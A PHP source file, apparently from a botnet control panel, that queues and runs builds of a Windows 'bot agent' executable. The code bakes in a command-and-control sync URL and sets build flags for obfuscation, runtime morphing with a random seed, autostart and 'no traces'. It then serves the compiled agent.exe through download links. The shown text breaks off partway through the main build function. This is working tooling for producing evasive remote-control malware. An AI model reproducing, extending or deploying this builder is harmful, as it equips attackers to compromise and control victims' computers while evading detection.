<?php
/**
 * Native bot agent (Rust) — build, storage, download URLs.
 * C++/cmake remains as fallback if cargo is missing.
 */

function bot_agent_project_root(): string {
    return dirname(__DIR__) . DIRECTORY_SEPARATOR . 'agent';
}

function bot_agent_rust_root(): string {
    return dirname(__DIR__) . DIRECTORY_SEPARATOR . 'agent-rs';
}

function bot_agent_storage_root(): string {
    $root = dirname(__DIR__) . DIRECTORY_SEPARATOR . 'storage' . DIRECTORY_SEPARATOR . 'bot_agents';
    if (!is_dir($root)) {
        @mkdir($root, 0755, true);
    }
    return $root;
}

function bot_agent_pool_token_sanitize(string $token): string {
    return preg_replace('/[^A-Za-z0-9]/', '', $token) ?? '';
}

function bot_agent_pool_dir(string $poolToken): string {
    $tok = bot_agent_pool_token_sanitize($poolToken);
    $dir = bot_agent_storage_root() . DIRECTORY_SEPARATOR . $tok;
    if ($tok !== '' && !is_dir($dir)) {
        @mkdir($dir, 0755, true);
    }
    return $dir;
}

function bot_agent_exe_path(string $poolToken): string {
    return bot_agent_pool_dir($poolToken) . DIRECTORY_SEPARATOR . 'agent.exe';
}

function bot_agent_build_log_path(string $poolToken): string {
    return bot_agent_pool_dir($poolToken) . DIRECTORY_SEPARATOR . 'build.log';
}

function bot_agent_progress_path(string $poolToken): string {
    return bot_agent_pool_dir($poolToken) . DIRECTORY_SEPARATOR . 'build_progress.json';
}

function bot_agent_job_path(string $poolToken): string {
    return bot_agent_pool_dir($poolToken) . DIRECTORY_SEPARATOR . 'build_job.json';
}

function bot_agent_progress_read(string $poolToken): array {
    $tok = bot_agent_pool_token_sanitize($poolToken);
    if ($tok === '') {
        return ['running' => 0];
    }
    $p = bot_agent_progress_path($tok);
    if (!is_file($p)) {
        return ['running' => 0];
    }
    $j = json_decode((string)@file_get_contents($p), true);
    if (!is_array($j)) {
        return ['running' => 0];
    }
    $ts = (int)($j['ts'] ?? 0);
    if (!empty($j['running']) && $ts > 0 && (time() - $ts) > 900) {
        $j['running'] = 0;
        $j['done'] = 1;
        $j['ok'] = 0;
        $j['error'] = $j['error'] ?? 'stale';
    }
    return $j;
}

function bot_agent_progress_public(array $p): array {
    return [
        'running' => !empty($p['running']) ? 1 : 0,
        'done' => !empty($p['done']) ? 1 : 0,
        'ok' => (int)($p['ok'] ?? 0),
        'pct' => (int)($p['pct'] ?? 0),
        'step' => (string)($p['step'] ?? ''),
        'line' => (string)($p['line'] ?? ''),
        't' => (string)($p['t'] ?? ''),
        'tag' => (string)($p['tag'] ?? ''),
        'error' => (string)($p['error'] ?? ''),
        'detail' => (string)($p['detail'] ?? ''),
        'log' => (string)($p['log'] ?? ''),
        'built_at' => (string)($p['built_at'] ?? ''),
        'size' => (int)($p['size'] ?? 0),
        'launch_command' => (string)($p['launch_command'] ?? ''),
        'agent' => $p['agent'] ?? null,
        'file' => (string)($p['file'] ?? ''),
        'ts' => (int)($p['ts'] ?? 0),
    ];
}

function bot_agent_progress_write(string $poolToken, array $evt): void {
    $tok = bot_agent_pool_token_sanitize($poolToken);
    if ($tok === '') {
        return;
    }
    $cur = bot_agent_progress_read($tok);
    if (isset($evt['tag'])) {
        $cur['tag'] = (string)$evt['tag'];
    }
    if (isset($evt['pct'])) {
        $cur['pct'] = max((int)($cur['pct'] ?? 0), min(99, (int)$evt['pct']));
    }
    if (isset($evt['t'])) {
        $cur['t'] = (string)$evt['t'];
    }
    if (isset($evt['step'])) {
        $cur['step'] = (string)$evt['step'];
    }
    if (isset($evt['line'])) {
        $line = substr((string)$evt['line'], 0, 240);
        $tag = (string)($cur['tag'] ?? '');
        if ($tag !== '' && preg_match('/\.exe$/i', $line) && stripos($line, $tag) === false) {
            $line = (string)($cur['step'] ?? 'cargo');
        }
        $cur['line'] = $line;
    }
    $done = !empty($evt['done']) || (($evt['t'] ?? '') === 'done');
    if ($done) {
        $cur['running'] = 0;
        $cur['done'] = 1;
        $cur['ok'] = (int)($evt['ok'] ?? 0);
        $cur['pct'] = !empty($evt['ok']) ? 100 : (int)($cur['pct'] ?? 0);
        foreach (['error', 'detail', 'launch_command', 'built_at', 'file'] as $k) {
            if (array_key_exists($k, $evt)) {
                $cur[$k] = $evt[$k];
            }
        }
        if (isset($evt['size'])) {
            $cur['size'] = (int)$evt['size'];
        }
        if (array_key_exists('agent', $evt)) {
            $cur['agent'] = $evt['agent'];
        }
        if (isset($evt['log'])) {
            $cur['log'] = substr((string)$evt['log'], -4000);
        }
    } else {
        $cur['running'] = 1;
        $cur['done'] = 0;
    }
    $cur['ts'] = time();
    @file_put_contents(bot_agent_progress_path($tok), json_encode($cur, JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES), LOCK_EX);
}

function bot_agent_worker_lock_path(): string {
    return dirname(__DIR__) . DIRECTORY_SEPARATOR . 'storage' . DIRECTORY_SEPARATOR . '.bot_agent_worker.lock';
}

function bot_agent_spawn_worker(): void {
    $lock = bot_agent_worker_lock_path();
    $dir = dirname($lock);
    if (!is_dir($dir)) {
        @mkdir($dir, 0755, true);
    }
    $fp = @fopen($lock, 'c');
    if ($fp) {
        if (!flock($fp, LOCK_EX | LOCK_NB)) {
            fclose($fp);
            return;
        }
        flock($fp, LOCK_UN);
        fclose($fp);
    }
    $script = dirname(__DIR__) . DIRECTORY_SEPARATOR . 'cron' . DIRECTORY_SEPARATOR . 'bot_agent_build_worker.php';
    if (!is_file($script)) {
        return;
    }
    $bin = function_exists('cfmd_php_cli') ? cfmd_php_cli() : 'php';
    $cmd = escapeshellarg($bin) . ' ' . escapeshellarg($script);
    $disabled = array_map('trim', explode(',', (string)ini_get('disable_functions')));
    $can = static function (string $fn) use ($disabled): bool {
        return function_exists($fn) && !in_array($fn, $disabled, true);
    };
    if (PHP_OS_FAMILY === 'Windows') {
        if ($can('popen')) {
            @pclose(@popen('start /B "" ' . $cmd . ' 2>NUL', 'r'));
        } elseif (function_exists('spawn_background_php')) {
            spawn_background_php($script);
        }
        return;
    }
    $bg = 'nohup ' . $cmd . ' >/dev/null 2>&1 &';
    if ($can('exec')) {
        @exec($bg);
        return;
    }
    if ($can('shell_exec')) {
        @shell_exec($bg);
        return;
    }
    if ($can('proc_open')) {
        $p = @proc_open($bg, [
            0 => ['file', '/dev/null', 'r'],
            1 => ['file', '/dev/null', 'w'],
            2 => ['file', '/dev/null', 'w'],
        ], $pipes);
        if (is_resource($p)) {
            @proc_close($p);
        }
        return;
    }
    if (function_exists('spawn_background_php')) {
        spawn_background_php($script);
    }
}

/** Compile queued agent jobs. Safe from php-fpm after fastcgi_finish_request. */
function bot_agent_build_worker_run(): void {
    $lockPath = bot_agent_worker_lock_path();
    $dir = dirname($lockPath);
    if (!is_dir($dir)) {
        @mkdir($dir, 0755, true);
    }
    $fp = @fopen($lockPath, 'c');
    if (!$fp || !flock($fp, LOCK_EX | LOCK_NB)) {
        if (is_resource($fp)) {
            fclose($fp);
        }
        return;
    }
    $root = bot_agent_storage_root();
    try {
        while (true) {
            $jobs = glob($root . DIRECTORY_SEPARATOR . '*' . DIRECTORY_SEPARATOR . 'build_job.json') ?: [];
            if (!$jobs) {
                break;
            }
            $jobFile = $jobs[0];
            $raw = json_decode((string)@file_get_contents($jobFile), true);
            @unlink($jobFile);
            if (!is_array($raw) || empty($raw['token'])) {
                continue;
            }
            $token = preg_replace('/[^A-Za-z0-9]/', '', (string)$raw['token']);
            if ($token === '') {
                continue;
            }
            try {
                $pdo = open_stats_pdo(false);
                $st = $pdo->prepare("SELECT * FROM bots WHERE token = ? LIMIT 1");
                $st->execute([$token]);
                $pool = $st->fetch(PDO::FETCH_ASSOC);
                if (!$pool) {
                    bot_agent_progress_write($token, ['t' => 'done', 'ok' => 0, 'error' => 'not found']);
                    continue;
                }
                $tag = bot_agent_tag_or_default((string)($raw['tag'] ?? ''));
                bot_agent_progress_write($token, ['tag' => $tag, 'pct' => 6, 't' => 'step', 'step' => 'prepare', 'line' => 'prepare']);
                $emit = static function (array $evt) use ($token, $tag): void {
                    $evt['tag'] = $tag;
                    bot_agent_progress_write($token, $evt);
                };
                $pool['_chain'] = is_array($raw['chain'] ?? null) ? $raw['chain'] : [];
                $result = bot_agent_build_pool(
                    $pdo,
                    $pool,
                    $emit,
                    $tag,
                    is_array($raw['morph'] ?? null) ? $raw['morph'] : null,
                    (string)($raw['host'] ?? '')
                );
                $done = [
                    't' => 'done',
                    'ok' => !empty($result['ok']) ? 1 : 0,
                    'error' => (string)($result['error'] ?? ''),
                    'built_at' => (string)($result['built_at'] ?? ''),
                    'size' => (int)($result['size'] ?? 0),
                    'launch_command' => (string)($result['launch_command'] ?? ''),
                    'agent' => $result['agent'] ?? null,
                    'tag' => $tag,
                    'file' => (string)($result['file'] ?? bot_agent_download_basename($tag)),
                ];
                if (empty($result['ok'])) {
                    $done['log'] = substr((string)($result['log'] ?? ''), -4000);
                    $done['detail'] = (string)($result['detail'] ?? '');
                }
                bot_agent_progress_write($token, $done);
                if (!empty($result['ok'])) {
                    try {
                        if (function_exists('dash_cache_flush')) {
                            dash_cache_flush();
                        }
                    } catch (Throwable $e) {
                    }
                }
            } catch (Throwable $e) {
                if (function_exists('cfmd_log')) {
                    cfmd_log('bot_build', 'worker crashed', $e);
                }
                bot_agent_progress_write($token, [
                    't' => 'done',
                    'ok' => 0,
                    'error' => 'build_crash',
                    'detail' => substr($e->getMessage(), 0, 240),
                ]);
            }
        }
    } finally {
        flock($fp, LOCK_UN);
        fclose($fp);
    }
}

function bot_agent_is_built(string $poolToken): bool {
    $path = bot_agent_exe_path($poolToken);
    return is_file($path) && filesize($path) > 4096;
}

const BOT_AGENT_MAX_BUILDS = 5;

function bot_agent_tag_or_default(string $tag): string {
    $tag = bot_agent_sanitize_build_tag($tag);
    return $tag !== '' ? $tag : 'build1';
}

function bot_agent_builds_dir(string $poolToken): string {
    $dir = bot_agent_pool_dir($poolToken) . DIRECTORY_SEPARATOR . 'builds';
    if (!is_dir($dir)) {
        @mkdir($dir, 0755, true);
    }
    return $dir;
}

function bot_agent_build_file(string $poolToken, string $tag): string {
    $tag = bot_agent_tag_or_default($tag);
    return bot_agent_builds_dir($poolToken) . DIRECTORY_SEPARATOR . $tag . '.exe';
}

function bot_agent_cargo_home(): string {
    $home = (string)(getenv('CARGO_HOME') ?: '');
    if ($home !== '' && is_dir($home)) {
        return rtrim($home, '\\/');
    }
    $user = (string)(getenv('HOME') ?: getenv('USERPROFILE') ?: '');
    if ($user !== '') {
        $c = rtrim($user, '\\/') . DIRECTORY_SEPARATOR . '.cargo';
        if (is_dir($c)) {
            return $c;
        }
    }
    foreach (['/usr/local/cargo', '/var/www/.cargo', '/root/.cargo'] as $c) {
        if (is_dir($c) && is_readable($c)) {
            return $c;
        }
    }
    return '';
}

function bot_agent_rustup_home(): string {
    $home = (string)(getenv('RUSTUP_HOME') ?: '');
    if ($home !== '' && is_dir($home)) {
        return rtrim($home, '\\/');
    }
    $user = (string)(getenv('HOME') ?: getenv('USERPROFILE') ?: '');
    if ($user !== '') {
        $c = rtrim($user, '\\/') . DIRECTORY_SEPARATOR . '.rustup';
        if (is_dir($c)) {
            return $c;
        }
    }
    foreach (['/usr/local/rustup', '/root/.rustup'] as $c) {
        if (is_dir($c)) {
            return $c;
        }
    }
    return '';
}

/** @return array{ready:bool,rust?:bool,cargo?:string,rustc?:string,linker?:string,target?:string,cross?:bool,reason?:string} */
function bot_agent_rust_toolchain(): array {
    if (!is_file(bot_agent_rust_root() . DIRECTORY_SEPARATOR . 'Cargo.toml')) {
        return ['ready' => false, 'reason' => 'no_rust_sources'];
    }
    $cargoHome = bot_agent_cargo_home();
    $cargoBin = $cargoHome !== '' ? $cargoHome . DIRECTORY_SEPARATOR . 'bin' : '';
    $cargo = bot_agent_which('cargo')
        ?: bot_agent_which('cargo.exe')
        ?: ($cargoBin !== '' ? bot_agent_which($cargoBin . DIRECTORY_SEPARATOR . (PHP_OS_FAMILY === 'Windows' ? 'cargo.exe' : 'cargo')) : '');
    $rustc = bot_agent_which('rustc')
        ?: bot_agent_which('rustc.exe')
        ?: ($cargoBin !== '' ? bot_agent_which($cargoBin . DIRECTORY_SEPARATOR . (PHP_OS_FAMILY === 'Windows' ? 'rustc.exe' : 'rustc')) : '');
    if ($cargo === '' || $rustc === '') {
        return ['ready' => false, 'reason' => 'no_rust'];
    }
    if (PHP_OS_FAMILY === 'Windows') {
        return [
            'ready' => true,
            'rust' => true,
            'cargo' => $cargo,
            'rustc' => $rustc,
            'target' => 'x86_64-pc-windows-msvc',
            'cross' => false,
        ];
    }
    $linker = bot_agent_which('x86_64-w64-mingw32-gcc-posix')
        ?: bot_agent_which('x86_64-w64-mingw32-gcc')
        ?: bot_agent_which('x86_64-w64-mingw32-g++-posix')
        ?: bot_agent_which('x86_64-w64-mingw32-g++');
    if ($linker === '') {
        return ['ready' => false, 'reason' => 'no_mingw_linker'];
    }
    return [
        'ready' => true,
        'rust' => true,
        'cargo' => $cargo,
        'rustc' => $rustc,
        'linker' => $linker,
        'windres' => bot_agent_which('x86_64-w64-mingw32-windres'),
        'target' => 'x86_64-pc-windows-gnu',
        'cross' => true,
    ];
}

/** @return array{ready:bool,rust?:bool,cmake?:string,gpp?:string,gcc?:string,windres?:string,cross?:bool,generator?:string,reason?:string} */
function bot_agent_toolchain(): array {
    static $cached = null;
    if (is_array($cached)) {
        return $cached;
    }
    $rust = bot_agent_rust_toolchain();
    if (!empty($rust['ready'])) {
        $cached = $rust;
        return $cached;
    }
    if (PHP_OS_FAMILY === 'Windows') {
        $cmake = bot_agent_which('cmake.exe') ?: bot_agent_which('cmake');
        $gpp = bot_agent_which('g++.exe') ?: bot_agent_which('g++');
        $w64 = 'C:\\w64devkit\\bin';
        if (is_dir($w64)) {
            if ($cmake === '' && is_file($w64 . '\\cmake.exe')) {
                $cmake = $w64 . '\\cmake.exe';
            }
            if ($gpp === '' && is_file($w64 . '\\g++.exe')) {
                $gpp = $w64 . '\\g++.exe';
            }
        }
        if ($cmake === '' || $gpp === '') {
            $cached = ['ready' => false, 'reason' => 'no_toolchain'];
            return $cached;
        }
        $windres = '';
        $gppDir = dirname($gpp);
        foreach ([$gppDir . '\\windres.exe', $w64 . '\\windres.exe'] as $wr) {
            if (is_file($wr)) {
                $windres = $wr;
                break;
            }
        }
        $cached = [
            'ready' => true,
            'cmake' => $cmake,
            'gpp' => $gpp,
            'windres' => $windres,
            'cross' => false,
            'generator' => 'MinGW Makefiles',
        ];
        return $cached;
    }

    $cmake = bot_agent_which('cmake');
    $gpp = bot_agent_which('x86_64-w64-mingw32-g++-posix')
        ?: bot_agent_which('x86_64-w64-mingw32-g++');
    $gcc = bot_agent_which('x86_64-w64-mingw32-gcc-posix')
        ?: bot_agent_which('x86_64-w64-mingw32-gcc');
    $windres = bot_agent_which('x86_64-w64-mingw32-windres');
    if ($cmake === '' || $gpp === '') {
        $cached = ['ready' => false, 'reason' => 'no_toolchain'];
        return $cached;
    }
    if ($gcc === '') {
        $gcc = $gpp;
    }
    $cached = [
        'ready' => true,
        'cmake' => $cmake,
        'gpp' => $gpp,
        'gcc' => $gcc,
        'windres' => $windres,
        'cross' => true,
        'generator' => 'Unix Makefiles',
    ];
    return $cached;
}

function bot_agent_which(string $bin): string {
    $bin = trim($bin);
    if ($bin === '') {
        return '';
    }
    if ((str_contains($bin, '/') || str_contains($bin, '\\')) && is_file($bin)) {
        return $bin;
    }
    $dirs = [];
    $path = getenv('PATH') ?: '';
    foreach (explode(PATH_SEPARATOR, $path) as $dir) {
        $dir = trim($dir);
        if ($dir !== '') {
            $dirs[] = $dir;
        }
    }
    foreach (['/usr/bin', '/usr/local/bin', '/bin', 'C:\\w64devkit\\bin', '/root/.cargo/bin', '/usr/local/cargo/bin'] as $extra) {
        if (!in_array($extra, $dirs, true)) {
            $dirs[] = $extra;
        }
    }
    foreach ($dirs as $dir) {
        $full = rtrim($dir, '\\/') . DIRECTORY_SEPARATOR . $bin;
        if (is_file($full)) {
            return $full;
        }
    }
    return '';
}

function bot_agent_write_config(string $syncUrl, string $destPath, string $buildTag = '', array $morph = []): string {
    require_once __DIR__ . '/bot_agent_morph.php';
    $morph = bot_agent_morph_normalize($morph);
    $tagEsc = addcslashes(bot_agent_sanitize_build_tag($buildTag), "\\\"\r\n");
    $seed = bot_agent_morph_seed();
    $seed32 = hexdec(substr($seed, 0, 8));
    $pollMs = 1500 + ((($seed32 >> 5) % 21) * 50);
    $obfOn = !empty($morph['obfuscate']) ? 1 : 0;
    $rtOn = !empty($morph['runtime_morph']) ? 1 : 0;
    $asOn = !empty($morph['autostart']) ? 1 : 0;
    $ntOn = !empty($morph['no_traces']) ? 1 : 0;
    $obfLv = bot_agent_morph_level($morph, 'obf_level');
    $morphLv = bot_agent_morph_level($morph, 'morph_level');
    $syncDef = $obfOn ? '' : addcslashes($syncUrl, "\\\"\r\n");
    $body = <<<HDR
#pragma once
#ifndef AGENT_SYNC_URL
#define AGENT_SYNC_URL "{$syncDef}"
#endif
#ifndef AGENT_OBFUSCATE
#define AGENT_OBFUSCATE {$obfOn}
#endif
#ifndef AGENT_MORPH_SEED
#define AGENT_MORPH_SEED "{$seed}"
#endif
#ifndef AGENT_RUNTIME_MORPH
#define AGENT_RUNTIME_MORPH {$rtOn}
#endif
#ifndef AGENT_AUTOSTART
#define AGENT_AUTOSTART {$asOn}
#endif
#ifndef AGENT_NO_TRACES
#define AGENT_NO_TRACES {$ntOn}
#endif
#ifndef AGENT_OBF_LEVEL
#define AGENT_OBF_LEVEL {$obfLv}
#endif
#ifndef AGENT_MORPH_LEVEL
#define AGENT_MORPH_LEVEL {$morphLv}
#endif
#ifndef AGENT_POLL_MS
#define AGENT_POLL_MS {$pollMs}
#endif
#ifndef AGENT_MAX_OUTPUT
#define AGENT_MAX_OUTPUT 64000
#endif
#ifndef AGENT_ID_SEED
#define AGENT_ID_SEED ""
#endif
#ifndef AGENT_BUILD_TAG
#define AGENT_BUILD_TAG "{$tagEsc}"
#endif

HDR;
    if (@file_put_contents($destPath, $body) === false) {
        return '';
    }
    $dfaPath = dirname($destPath) . DIRECTORY_SEPARATOR . 'dfa.inc';
    if (!bot_agent_write_dfa_inc($dfaPath, $syncUrl, $seed, $obfOn === 1)) {
        @unlink($destPath);
        return '';
    }
    return $seed;
}

function bot_agent_build_env(): array {
    $env = [];
    foreach ($_SERVER as $k => $v) {
        if (!is_string($v)) {
            continue;
        }
        if (str_starts_with($k, 'HTTP_') || in_array($k, ['argv', 'argc'], true)) {
            continue;
        }
        $env[$k] = $v;
    }
    foreach ($_ENV as $k => $v) {
        if (is_string($v)) {
            $env[$k] = $v;
        }
    }
    $tmp = sys_get_temp_dir();
    $path = (string)($env['PATH'] ?? getenv('PATH') ?: '');
    foreach (['/usr/bin', '/usr/local/bin', '/bin', '/root/.cargo/bin', '/usr/local/cargo/bin'] as $extra) {
        if ($extra !== '' && !str_contains($path, $extra)) {
            $path = $extra . PATH_SEPARATOR . $path;
        }
    }
    $env['PATH'] = $path;
    $cargoHome = bot_agent_cargo_home();
    if ($cargoHome !== '') {
        $env['CARGO_HOME'] = $cargoHome;
    }
    $rustupHome = bot_agent_rustup_home();
    if ($rustupHome !== '') {
        $env['RUSTUP_HOME'] = $rustupHome;
    }
    $env['CMAKE_BUILD_PARALLEL_LEVEL'] = '1';
    $env['MAKEFLAGS'] = '-j1';
    if (PHP_OS_FAMILY === 'Windows') {
        $env['SYSTEMROOT'] = $env['SYSTEMROOT'] ?? $env['SystemRoot'] ?? 'C:\\Windows';
        $env['SystemRoot'] = $env['SystemRoot'] ?? $env['SYSTEMROOT'];
        $env['COMSPEC'] = $env['COMSPEC'] ?? $env['SYSTEMROOT'] . '\\System32\\cmd.exe';
        $profile = $env['USERPROFILE'] ?? '';
        if ($profile !== '') {
            $env['LOCALAPPDATA'] = $env['LOCALAPPDATA'] ?? $profile . '\\AppData\\Local';
            $env['APPDATA'] = $env['APPDATA'] ?? $profile . '\\AppData\\Roaming';
        }
        $env['TEMP'] = $env['TEMP'] ?? $tmp;
        $env['TMP'] = $env['TMP'] ?? $tmp;
        $w64 = 'C:\\w64devkit\\bin';
        if (is_dir($w64)) {
            $path = $env['PATH'] ?? '';
            if (!str_contains($path, $w64)) {
                $env['PATH'] = $w64 . PATH_SEPARATOR . $path;
            }
        }
    }
    return $env;
}

function bot_agent_cmd_nice(array $cmd): array {
    if ($cmd === [] || PHP_OS_FAMILY === 'Windows') {
        return $cmd;
    }
    $nice = bot_agent_which('nice');
    if ($nice === '') {
        return $cmd;
    }
    return array_merge([$nice, '-n', '15'], $cmd);
}

/** @return array{ok:bool,code:int,output:string} */
function bot_agent_run_cmd(string $cwd, array $cmd, array $env, int $timeoutSec = 300, ?callable $onLine = null): array {
    $descriptors = [
        0 => ['pipe', 'r'],
        1 => ['pipe', 'w'],
        2 => ['pipe', 'w'],
    ];
    $proc = @proc_open($cmd, $descriptors, $pipes, $cwd, $env, ['bypass_shell' => true]);
    if (!is_resource($proc)) {
        return ['ok' => false, 'code' => -1, 'output' => 'proc_open failed: ' . implode(' ', $cmd)];
    }
    fclose($pipes[0]);
    stream_set_blocking($pipes[1], false);
    stream_set_blocking($pipes[2], false);
    $stdout = '';
    $stderr = '';
    $carry = '';
    $start = time();
    $pump = static function ($chunk, string $which) use (&$carry, &$stdout, &$stderr, $onLine): void {
        if ($chunk === '' || $chunk === false) {
            return;
        }
        if ($which === 'out') {
            $stdout .= $chunk;
        } else {
            $stderr .= $chunk;
        }
        $carry .= str_replace(["\r\n", "\r"], "\n", (string)$chunk);
        while (($p = strpos($carry, "\n")) !== false) {
            $line = trim(substr($carry, 0, $p));
            $carry = substr($carry, $p + 1);
            if ($line !== '' && $onLine) {
                $onLine($line);
            }
        }
    };
    while (true) {
        $pump(stream_get_contents($pipes[1]), 'out');
        $pump(stream_get_contents($pipes[2]), 'err');
        $st = proc_get_status($proc);
        if (!$st['running']) {
            break;
        }
        if ((time() - $start) > $timeoutSec) {
            proc_terminate($proc);
            $pump(stream_get_contents($pipes[1]), 'out');
            $pump(stream_get_contents($pipes[2]), 'err');
            if ($carry !== '' && $onLine) {
                $onLine(trim($carry));
            }
            fclose($pipes[1]);
            fclose($pipes[2]);
            proc_close($proc);
            return ['ok' => false, 'code' => 124, 'output' => trim($stdout . "\n" . $stderr) . "\n[timeout {$timeoutSec}s]"];
        }
        usleep(80000);
    }
    $pump(stream_get_contents($pipes[1]), 'out');
    $pump(stream_get_contents($pipes[2]), 'err');
    if ($carry !== '' && $onLine) {
        $onLine(trim($carry));
    }
    fclose($pipes[1]);
    fclose($pipes[2]);
    $code = proc_close($proc);
    return ['ok' => $code === 0, 'code' => $code, 'output' => trim($stdout . ($stderr !== '' ? "\n" . $stderr : ''))];
}

function bot_agent_log_hint(string $log): string {
    $lines = preg_split('/\R/', $log) ?: [];
    $hits = [];
    foreach ($lines as $line) {
        $line = trim($line);
        if ($line === '') {
            continue;
        }
        if (preg_match('/^make: \*\*\*/', $line)) {
            continue;
        }
        if (preg_match('/error:|undefined reference|fatal error|No such file|No rule to make|cannot find/i', $line)) {
            $hits[] = $line;
        }
    }
    if ($hits) {
        return implode("\n", array_slice($hits, -8));
    }
    $useful = [];
    foreach ($lines as $line) {
        $line = trim($line);
        if ($line !== '' && !preg_match('/^make: \*\*\*/', $line)) {
            $useful[] = $line;
        }
    }
    return implode("\n", array_slice($useful, -6));
}

function bot_agent_clip(string $s, int $len): string {
    if ($len === 0) {
        return '';
    }
    if ($len < 0) {
        return strlen($s) > abs($len) ? substr($s, $len) : $s;
    }
    return strlen($s) > $len ? substr($s, 0, $len) : $s;
}

function bot_agent_progress_from_line(string $line, string $phase): array {
    $evt = ['t' => 'log', 'line' => bot_agent_clip($line, 220), 'step' => $phase];
    if (preg_match('/\[\s*(\d+)\s*%\]/', $line, $m)) {
        $pct = (int)$m[1];
        $evt['pct'] = $phase === 'configure'
            ? min(28, 12 + (int)($pct * 0.16))
            : min(92, 30 + (int)($pct * 0.62));
    }
    if (preg_match('/(?:Building CXX object|Building C object).+[\/\\\\]((?:src[\/\\\\])?[^\/\\\\]+\.(?:cpp|c|S|rc))/i', $line, $m)) {
        $evt['t'] = 'step';
        $evt['step'] = 'compile';
        $evt['file'] = basename(str_replace('\\', '/', $m[1]));
    } elseif (preg_match('/^\s*Compiling\s+(\S+)/i', $line, $m)) {
        $evt['t'] = 'step';
        $evt['step'] = 'compile';
        $evt['file'] = $m[1];
        $evt['pct'] = $evt['pct'] ?? 55;
    } elseif (preg_match('/Finished `release`|Finished release/i', $line)) {
        $evt['t'] = 'step';
        $evt['step'] = 'link';
        $evt['pct'] = 90;
    } elseif (preg_match('/Linking CXX executable\s+(\S+)/i', $line, $m)) {
        $evt['t'] = 'step';
        $evt['step'] = 'link';
        $evt['file'] = basename($m[1]);
        $evt['pct'] = $evt['pct'] ?? 90;
    } elseif (preg_match('/Configuring done|Generating done|-- Build files have been written/i', $line)) {
        $evt['t'] = 'step';
        $evt['step'] = 'configure';
        $evt['pct'] = $evt['pct'] ?? 28;
    }
    return $evt;
}

function bot_agent_validate_pe(string $path): ?string {
    if (!is_file($path) || filesize($path) < 4096) {
        return 'missing_or_small';
    }
    $fh = @fopen($path, 'rb');
    if (!$fh) {
        return 'unreadable';
    }
    $head = fread($fh, 64);
    fclose($fh);
    if ($head === false || strlen($head) < 64 || substr($head, 0, 2) !== 'MZ') {
        return 'not_pe';
    }
    return null;
}

function build_bot_agent_exe_url(string $protocol, string $host, string $streamPath, string $once = ''): string {
    $base = rtrim($protocol . $host, '/');
    $id = sanitize_stream_path($streamPath);
    if ($id === '') {
        return '';
    }
    $o = preg_replace('/[^a-zA-Z0-9]/', '', $once) ?? '';
    if ($o !== '') {
        return $base . '/bot/' . $id . '/' . $o . '/agent.exe';
    }
    return $base . '/bot/' . $id . '/agent.exe';
}

/** @return array{built:int,built_at:string,size:int,sync:string,tag:string,morph:array,toolchain:array,builds:array,build_slots:int} */
function bot_agent_meta(array $pool, ?PDO $pdo = null): array {
    $tok = (string)($pool['token'] ?? '');
    $built = bot_agent_is_built($tok);
    require_once __DIR__ . '/bot_agent_morph.php';
    if (!$pdo instanceof PDO) {
        try {
            $pdo = function_exists('open_stats_pdo') ? open_stats_pdo(false) : null;
        } catch (Throwable $e) {
            $pdo = null;
        }
    }
    $builds = $pdo instanceof PDO ? bot_agent_builds_public($pdo, $tok) : [];
    return [
        'built' => ($built || $builds !== []) ? 1 : 0,
        'built_at' => (string)($pool['agent_built_at'] ?? ''),
        'size' => $built ? (int)filesize(bot_agent_exe_path($tok)) : 0,
        'sync' => (string)($pool['agent_sync_url'] ?? ''),
        'tag' => bot_agent_tag_or_default((string)($pool['agent_build_tag'] ?? '')),
        'filename' => bot_agent_download_basename((string)($pool['agent_build_tag'] ?? '')),
        'morph' => bot_agent_morph_from_pool($pool),
        'toolchain' => bot_agent_toolchain(),
        'builds' => $builds,
        'build_slots' => BOT_AGENT_MAX_BUILDS,
        'build_used' => count($builds),
    ];
}

/**
 * @return array{ok:int,error?:string,built_at?:string,size?:int,launch_command?:string,agent?:array,log?:string}
 */
function bot_agent_build_pool(PDO &$pdo, array $pool, ?callable $onProgress = null, string $buildTag = '', ?array $morphOpts = null, string $syncHost = ''): array {
    $push = static function (array $evt) use ($onProgress): void {
        if ($onProgress) {
            $onProgress($evt);
        }
    };
    $token = bot_agent_pool_token_sanitize((string)($pool['token'] ?? ''));
    $path = sanitize_stream_path((string)($pool['stream_path'] ?? ''));
    $buildTag = bot_agent_tag_or_default($buildTag);
    require_once __DIR__ . '/bot_agent_morph.php';
    $morph = $morphOpts !== null ? bot_agent_morph_normalize($morphOpts) : bot_agent_morph_from_pool($pool);
    bot_agent_save_morph_opts($pdo, $token, $morph);
    if ($token === '' || $path === '') {
        return ['ok' => 0, 'error' => 'bad_pool'];
    }
    if (!bot_agent_builds_can_add($pdo, $token, $buildTag)) {
        return ['ok' => 0, 'error' => 'max_builds'];
    }

    $tool = bot_agent_toolchain();
    if (empty($tool['ready'])) {
        $reason = (string)($tool['reason'] ?? 'no_toolchain');
        if (in_array($reason, ['no_rust', 'no_mingw_linker', 'no_rust_sources'], true)) {
            $reason = 'no_toolchain';
        }
        return ['ok' => 0, 'error' => $reason];
    }

    $project = bot_agent_project_root();
    $rustRoot = bot_agent_rust_root();
    $useRust = !empty($tool['rust']);
    if ($useRust && !is_file($rustRoot . DIRECTORY_SEPARATOR . 'Cargo.toml')) {
        return ['ok' => 0, 'error' => 'no_sources'];
    }
    if (!$useRust && !is_file($project . DIRECTORY_SEPARATOR . 'CMakeLists.txt')) {
        return ['ok' => 0, 'error' => 'no_sources'];
    }

    $syncs = bot_sync_urls_for_pool($pdo, $pool);
    $sync = $syncs[0] ?? '';
    $picked = function_exists('panel_domain_normalize') ? panel_domain_normalize($syncHost) : trim($syncHost);
    $allowed = function_exists('bot_c2_pick_hosts') ? bot_c2_pick_hosts($pdo, $pool) : [];
    if ($picked !== '' && in_array($picked, $allowed, true) && function_exists('bot_sync_url_for_host')) {
        $over = bot_sync_url_for_host($pool, $picked);
        if ($over !== '') {
            $sync = $over;
        }
    } else {
        $picked = '';
        if ($sync !== '') {
            $parts = parse_url($sync);
            $picked = function_exists('panel_domain_normalize')
                ? panel_domain_normalize((string)($parts['host'] ?? ''))
                : (string)($parts['host'] ?? '');
        }
    }
    if ($sync === '') {
        $needVps = bot_pool_vps_host($pool) === '' && !bot_allow_panel_c2();
        return ['ok' => 0, 'error' => $needVps ? 'no_bridge' : 'no_sync'];
    }

    $poolDir = bot_agent_pool_dir($token);
    $genDir = $poolDir . DIRECTORY_SEPARATOR . 'gen';
    $buildDir = $poolDir . DIRECTORY_SEPARATOR . 'build';
